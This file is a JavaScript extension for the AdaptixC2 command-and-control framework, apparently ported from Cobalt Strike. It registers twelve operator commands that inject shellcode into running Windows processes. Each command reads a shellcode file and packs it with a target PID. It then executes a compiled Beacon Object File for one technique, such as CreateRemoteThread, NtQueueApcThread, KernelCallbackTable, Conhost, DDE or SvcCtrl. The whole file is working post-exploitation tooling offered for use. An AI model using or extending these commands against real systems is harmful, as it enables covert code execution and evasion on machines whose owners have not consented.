// ========================================
// Injection BOF Extension for AdaptixC2
// Converted from Cobalt Strike .cna format
// ========================================

var metadata = {
    name: "Injection-BOF",
    description: "BOF implementations for various process injection techniques"
};

// ========================================
// Injection Commands
// ========================================

// CreateRemoteThread Injection
var cmd_createremotethread = ax.create_command("createremotethread", "CreateRemoteThread injection technique", "createremotethread 1234 /path/to/shellcode.bin");
cmd_createremotethread.addArgInt("pid", true, "Process ID to inject into (0 for spawnto)");
cmd_createremotethread.addArgString("shellcode", true, "Path to shellcode file");
cmd_createremotethread.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parsed_json["pid"];
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("int,bin", [pid, shellcode]);
    let bof_path = ax.script_dir() + "createremotethread/createremotethread." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: CreateRemoteThread injection");
});

// SetThreadContext Injection
var cmd_setthreadcontext = ax.create_command("setthreadcontext", "SetThreadContext injection technique", "setthreadcontext 1234 /path/to/shellcode.bin");
cmd_setthreadcontext.addArgInt("pid", true, "Process ID to inject into (0 for spawnto)");
cmd_setthreadcontext.addArgString("shellcode", true, "Path to shellcode file");
cmd_setthreadcontext.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parsed_json["pid"];
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("int,bin", [pid, shellcode]);
    let bof_path = ax.script_dir() + "setthreadcontext/setthreadcontext." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: SetThreadContext injection");
});

// NtCreateThread Injection
var cmd_ntcreatethread = ax.create_command("ntcreatethread", "NtCreateThread injection technique with syscall loading", "ntcreatethread 1234 /path/to/shellcode.bin");
cmd_ntcreatethread.addArgInt("pid", true, "Process ID to inject into (0 for spawnto)");
cmd_ntcreatethread.addArgString("shellcode", true, "Path to shellcode file");
cmd_ntcreatethread.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parsed_json["pid"];
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("int,bin", [pid, shellcode]);
    let bof_path = ax.script_dir() + "ntcreatethread/ntcreatethread." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: NtCreateThread injection");
});

// NtQueueApcThread Injection
var cmd_ntqueueapcthread = ax.create_command("ntqueueapcthread", "NtQueueApcThread injection technique with syscall loading", "ntqueueapcthread 1234 /path/to/shellcode.bin");
cmd_ntqueueapcthread.addArgInt("pid", true, "Process ID to inject into (0 for spawnto)");
cmd_ntqueueapcthread.addArgString("shellcode", true, "Path to shellcode file");
cmd_ntqueueapcthread.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parsed_json["pid"];
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("int,bin", [pid, shellcode]);
    let bof_path = ax.script_dir() + "ntqueueapcthread/ntqueueapcthread." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: NtQueueApcThread injection");
});

// KernelCallbackTable Injection
var cmd_kernelcallbacktable = ax.create_command("kernelcallbacktable", "KernelCallbackTable injection technique (targets GUI processes only)", "kernelcallbacktable 1234 /path/to/shellcode.bin");
cmd_kernelcallbacktable.addArgInt("pid", true, "Process ID with GUI to inject into");
cmd_kernelcallbacktable.addArgString("shellcode", true, "Path to shellcode file");
cmd_kernelcallbacktable.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parsed_json["pid"];
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("int,bin", [pid, shellcode]);
    let bof_path = ax.script_dir() + "kernelcallbacktable/kernelcallbacktable." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: KernelCallbackTable injection");
});

// Tooltip Injection
var cmd_tooltip = ax.create_command("tooltip", "Tooltip injection technique (targets processes with tooltips)", "tooltip 1234 /path/to/shellcode.bin");
cmd_tooltip.addArgInt("pid", true, "Process ID with tooltip windows");
cmd_tooltip.addArgString("shellcode", true, "Path to shellcode file");
cmd_tooltip.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parsed_json["pid"];
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("int,bin", [pid, shellcode]);
    let bof_path = ax.script_dir() + "tooltip/tooltip." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Tooltip injection");
});

// UxSubclassInfo Injection (Explorer only)
var cmd_uxsubclassinfo = ax.create_command("uxsubclassinfo", "UxSubclassInfo injection technique (targets explorer.exe only)", "uxsubclassinfo /path/to/shellcode.bin");
cmd_uxsubclassinfo.addArgString("shellcode", true, "Path to shellcode file");
cmd_uxsubclassinfo.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("bin", [shellcode]);
    let bof_path = ax.script_dir() + "uxsubclassinfo/uxsubclassinfo." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: UxSubclassInfo injection (explorer.exe)");
});

// Clipboard Injection
var cmd_clipboardinject = ax.create_command("clipboardinject", "Clipboard injection technique (targets processes with clipboard windows)", "clipboardinject 1234 /path/to/shellcode.bin");
cmd_clipboardinject.addArgInt("pid", true, "Process ID with clipboard window");
cmd_clipboardinject.addArgString("shellcode", true, "Path to shellcode file");
cmd_clipboardinject.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parsed_json["pid"];
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("int,bin", [pid, shellcode]);
    let bof_path = ax.script_dir() + "clipboardinject/clipboardinject." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Clipboard injection");
});

// Conhost Injection
var cmd_conhost = ax.create_command("conhost", "Conhost injection technique (targets conhost.exe processes)", "conhost 1234 /path/to/shellcode.bin");
cmd_conhost.addArgInt("pid", true, "Process ID of conhost.exe");
cmd_conhost.addArgString("shellcode", true, "Path to shellcode file");
cmd_conhost.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parsed_json["pid"];
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("int,bin", [pid, shellcode]);
    let bof_path = ax.script_dir() + "conhost/conhost." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Conhost injection");
});

// CTray Injection (Explorer only)
var cmd_ctray = ax.create_command("ctray", "CTray injection technique (targets explorer.exe only)", "ctray /path/to/shellcode.bin");
cmd_ctray.addArgString("shellcode", true, "Path to shellcode file");
cmd_ctray.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("bin", [shellcode]);
    let bof_path = ax.script_dir() + "ctray/ctray." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: CTray injection (explorer.exe)");
});

// DDE Injection (Explorer only)
var cmd_dde = ax.create_command("dde", "DDE injection technique (targets explorer.exe only, executes shellcode 4 times)", "dde /path/to/shellcode.bin");
cmd_dde.addArgString("shellcode", true, "Path to shellcode file (WARNING: Shellcode executes FOUR times!)");
cmd_dde.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("bin", [shellcode]);
    let bof_path = ax.script_dir() + "dde/dde." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: DDE injection (explorer.exe)");
});

// SvcCtrl Injection
var cmd_svcctrl = ax.create_command("svcctrl", "SvcCtrl injection technique (targets service-hosting processes)", "svcctrl 1234 /path/to/shellcode.bin");
cmd_svcctrl.addArgInt("pid", true, "Process ID hosting services (svchost.exe, spoolsrv.exe)");
cmd_svcctrl.addArgString("shellcode", true, "Path to shellcode file");
cmd_svcctrl.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parsed_json["pid"];
    let shellcode_path = parsed_json["shellcode"];

    let shellcode = ax.read_file(shellcode_path);
    if (!shellcode) {
        ax.error(id, "Failed to read shellcode file: " + shellcode_path);
        return;
    }

    let bof_params = ax.bof_pack("int,bin", [pid, shellcode]);
    let bof_path = ax.script_dir() + "svcctrl/svcctrl." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: SvcCtrl injection");
});

// Register the command group
var group_injection = ax.create_commands_group("Injection-BOF", [
    cmd_createremotethread,
    cmd_setthreadcontext,
    cmd_ntcreatethread,
    cmd_ntqueueapcthread,
    cmd_kernelcallbacktable,
    cmd_tooltip,
    cmd_uxsubclassinfo,
    cmd_clipboardinject,
    cmd_conhost,
    cmd_ctray,
    cmd_dde,
    cmd_svcctrl
]);
ax.register_commands_group(group_injection, ["beacon", "gopher"], ["windows"], []);
